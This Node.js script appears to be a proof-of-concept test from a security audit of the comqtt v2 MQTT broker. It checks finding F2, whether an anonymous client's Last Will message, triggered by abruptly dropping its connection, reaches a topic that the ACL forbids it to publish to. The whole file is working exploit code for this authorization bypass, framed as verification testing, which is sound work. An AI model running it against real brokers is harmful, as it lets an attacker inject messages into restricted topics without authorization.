#!/usr/bin/env node
// Representative dynamic test for F2: Will authorization bypass.
// Target: comqtt v2 in anonymous mode with an active topic ACL.
// Precondition: the broker allows subscription to the restricted topic but
// denies ordinary PUBLISH to it. The Will path uses the restricted topic.

const mqtt = require('mqtt');

const BROKER = process.env.MQTT_URL || 'mqtt://localhost:1883';
const RESTRICTED_TOPIC = process.env.RESTRICTED_TOPIC || 'admin/secret';
const WILL_PAYLOAD = process.env.WILL_PAYLOAD || 'WILL_ACL_BYPASS';
const CLIENT_ID = process.env.WILL_CLIENT_ID || 'will-acl-test';

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

async function main() {
  console.log('F2 representative test: Will authorization bypass');
  console.log('Broker:', BROKER);

  const subscriber = mqtt.connect(BROKER, {
    clientId: `sub-${Date.now()}`,
    clean: true,
    reconnectPeriod: 0,
    protocolVersion: 4,
  });
  await new Promise((resolve, reject) => {
    subscriber.once('connect', resolve);
    subscriber.once('error', reject);
  });

  let received = null;
  subscriber.on('message', (topic, payload) => {
    if (topic === RESTRICTED_TOPIC) received = payload.toString();
  });
  await new Promise((resolve, reject) => {
    subscriber.subscribe(RESTRICTED_TOPIC, { qos: 1 }, (err) => err ? reject(err) : resolve());
  });
  await sleep(300);

  const adversary = mqtt.connect(BROKER, {
    clientId: CLIENT_ID,
    clean: true,
    reconnectPeriod: 0,
    protocolVersion: 4,
    will: {
      topic: RESTRICTED_TOPIC,
      payload: WILL_PAYLOAD,
      qos: 1,
      retain: false,
    },
  });
  await new Promise((resolve, reject) => {
    adversary.once('connect', resolve);
    adversary.once('error', reject);
  });
  await sleep(300);
  adversary.stream.destroy();
  await sleep(1500);

  console.log('Restricted-topic payload observed:', received || '(none)');
  if (received === WILL_PAYLOAD) {
    console.log('CONFIRMED: Will payload reached the restricted topic.');
    process.exitCode = 0;
  } else {
    console.log('NOT_REPRODUCED: the Will payload was not observed.');
    process.exitCode = 1;
  }
  subscriber.end(true);
}

main().catch((err) => {
  console.error(err.message);
  process.exitCode = 1;
});
